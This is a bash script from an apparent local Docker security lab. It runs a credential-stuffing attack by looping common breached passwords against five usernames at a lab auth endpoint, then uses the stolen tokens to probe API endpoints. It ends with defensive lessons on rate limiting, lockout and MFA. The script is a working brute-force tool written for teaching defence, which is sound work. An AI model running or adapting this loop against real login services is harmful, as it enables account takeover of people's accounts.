#!/usr/bin/env bash
# =============================================================================
# Scenario 3: Credential Stuffing
# =============================================================================
# EDUCATIONAL PURPOSE ONLY -- runs against your own local Docker environment.
#
# Attack narrative:
#   1. Attacker has a list of common passwords
#   2. Attacker runs them against the auth endpoint for known usernames
#   3. We track: how many attempts before a successful hit
#   4. We check whether rate limiting or alerts triggered
#   5. We measure detection time vs attack speed
#
# This demonstrates why:
#   - Rate limiting is essential on auth endpoints
#   - Account lockout policies prevent brute force
#   - Monitoring for abnormal login patterns catches attacks early
#   - Strong, unique passwords defeat credential stuffing
# =============================================================================
set -euo pipefail

AUTH_URL="http://auth-server:8081"

echo "================================================================"
echo "  SCENARIO 3: Credential Stuffing"
echo "================================================================"
echo ""
echo "  The attacker has a list of common passwords and tries them"
echo "  against known usernames on the auth endpoint."
echo ""

# Common passwords list (from well-known breach datasets)
PASSWORDS=(
    "password" "123456" "password123" "admin" "letmein"
    "welcome" "monkey" "dragon" "master" "qwerty"
    "login" "abc123" "starwars" "trustno1" "iloveyou"
    "password1" "sunshine" "princess" "football" "shadow"
    # The actual password for eve (a weak password user):
    "password123"
)

TARGET_USERS=("alice" "bob" "charlie" "diana" "eve")

TOTAL_ATTEMPTS=0
SUCCESSES=0
FAILURES=0
START_TIME=$(date +%s)

echo "--- Step 1: Running credential stuffing attack ---"
echo ""
echo "  Passwords to try: ${#PASSWORDS[@]}"
echo "  Target users: ${#TARGET_USERS[@]}"
echo "  Total combinations: $(( ${#PASSWORDS[@]} * ${#TARGET_USERS[@]} ))"
echo ""

declare -A COMPROMISED

for user in "${TARGET_USERS[@]}"; do
    echo "  Attacking user: $user"
    for password in "${PASSWORDS[@]}"; do
        TOTAL_ATTEMPTS=$((TOTAL_ATTEMPTS + 1))

        RESPONSE=$(curl -sf -X POST "$AUTH_URL/auth/login" \
            -H "Content-Type: application/json" \
            -d "{\"username\":\"$user\",\"password\":\"$password\"}" 2>/dev/null || echo '{"error":"request failed"}')

        TOKEN=$(echo "$RESPONSE" | jq -r '.token // empty')

        if [ -n "$TOKEN" ]; then
            SUCCESSES=$((SUCCESSES + 1))
            echo "    [HIT!] $user:$password -- COMPROMISED (attempt #$TOTAL_ATTEMPTS)"
            COMPROMISED["$user"]="$password"
            break  # Move to next user after successful login
        else
            FAILURES=$((FAILURES + 1))
        fi

        # Small delay to simulate real attack pacing
        sleep 0.05
    done
done

END_TIME=$(date +%s)
DURATION=$((END_TIME - START_TIME))

echo ""
echo "--- Step 2: Attack results ---"
echo ""
echo "  Total attempts:  $TOTAL_ATTEMPTS"
echo "  Successful:      $SUCCESSES"
echo "  Failed:          $FAILURES"
echo "  Duration:        ${DURATION}s"
echo "  Rate:            $(( TOTAL_ATTEMPTS / (DURATION + 1) )) attempts/sec"
echo ""

if [ $SUCCESSES -gt 0 ]; then
    echo "  Compromised accounts:"
    for user in "${!COMPROMISED[@]}"; do
        echo "    - $user (password: ${COMPROMISED[$user]})"
    done
else
    echo "  No accounts compromised. Strong passwords held."
fi
echo ""

# --- Step 3: Check if rate limiting activated ---
echo "--- Step 3: Detection check ---"
echo ""
echo "  Checking auth server logs for detection signals..."

AUTH_LOG_FAILURES=$(docker exec zt-log-collector sh -c 'cat /var/log/auth/auth.log 2>/dev/null | grep "auth_failure" | wc -l' 2>/dev/null || echo "unknown")
echo "  Total auth failures in logs: $AUTH_LOG_FAILURES"
echo ""

if [ "$AUTH_LOG_FAILURES" != "unknown" ] && [ "$AUTH_LOG_FAILURES" -gt 20 ]; then
    echo "  [!] DETECTION SIGNAL: $AUTH_LOG_FAILURES failed login attempts detected."
    echo "  In a monitored environment, this would trigger an alert."
else
    echo "  Detection signals may be limited. Check rate limiting configuration."
fi
echo ""

# --- Step 4: Blast radius of compromised accounts ---
if [ $SUCCESSES -gt 0 ]; then
    echo "--- Step 4: Blast radius of compromised accounts ---"
    echo ""

    for user in "${!COMPROMISED[@]}"; do
        echo "  Testing access for compromised user: $user"
        LOGIN_RESP=$(curl -sf -X POST "$AUTH_URL/auth/login" \
            -H "Content-Type: application/json" \
            -d "{\"username\":\"$user\",\"password\":\"${COMPROMISED[$user]}\"}" 2>/dev/null)
        TOKEN=$(echo "$LOGIN_RESP" | jq -r '.token')
        ROLE=$(echo "$LOGIN_RESP" | jq -r '.role')

        echo "    Role: $ROLE"

        ENDPOINTS=("/api/users" "/api/data" "/api/admin" "/api/export")
        accessible=0
        for ep in "${ENDPOINTS[@]}"; do
            code=$(curl -sf -o /dev/null -w "%{http_code}" \
                -H "Authorization: Bearer $TOKEN" \
                "http://api-server:8082$ep" 2>/dev/null || echo "000")
            if [ "$code" = "200" ]; then
                accessible=$((accessible + 1))
                echo "    [ACCESS] $ep"
            else
                echo "    [DENIED] $ep"
            fi
        done
        echo "    Blast radius: $accessible of ${#ENDPOINTS[@]} endpoints"
        echo ""
    done
fi

echo "================================================================"
echo "  SCENARIO 3 SUMMARY"
echo "================================================================"
echo ""
echo "  Attack type:      Credential stuffing"
echo "  Total attempts:   $TOTAL_ATTEMPTS"
echo "  Accounts hit:     $SUCCESSES of ${#TARGET_USERS[@]}"
echo "  Attack duration:  ${DURATION}s"
echo "  Rate limiting:    $([ "${RATE_LIMIT_ENABLED:-false}" = "true" ] && echo "ENABLED" || echo "DISABLED")"
echo ""
echo "  LESSONS:"
echo "    1. Weak passwords (password123) fall to credential stuffing"
echo "    2. Rate limiting would have slowed/stopped this attack"
echo "    3. Account lockout after N failures stops brute force"
echo "    4. MFA makes stolen passwords useless"
echo "    5. $TOTAL_ATTEMPTS failed logins in ${DURATION}s is a clear detection signal"
echo ""
echo "  TRY THIS: Edit configs/auth-config.json to enable rate limiting,"
echo "  then run this scenario again. See how the results change."

# Save results
mkdir -p /var/log/attack
cat > /var/log/attack/scenario-3.log <<EOF
{
    "scenario": "credential-stuffing",
    "timestamp": "$(date -u +%Y-%m-%dT%H:%M:%SZ)",
    "total_attempts": $TOTAL_ATTEMPTS,
    "successes": $SUCCESSES,
    "failures": $FAILURES,
    "duration_seconds": $DURATION,
    "rate_limiting": false
}
EOF
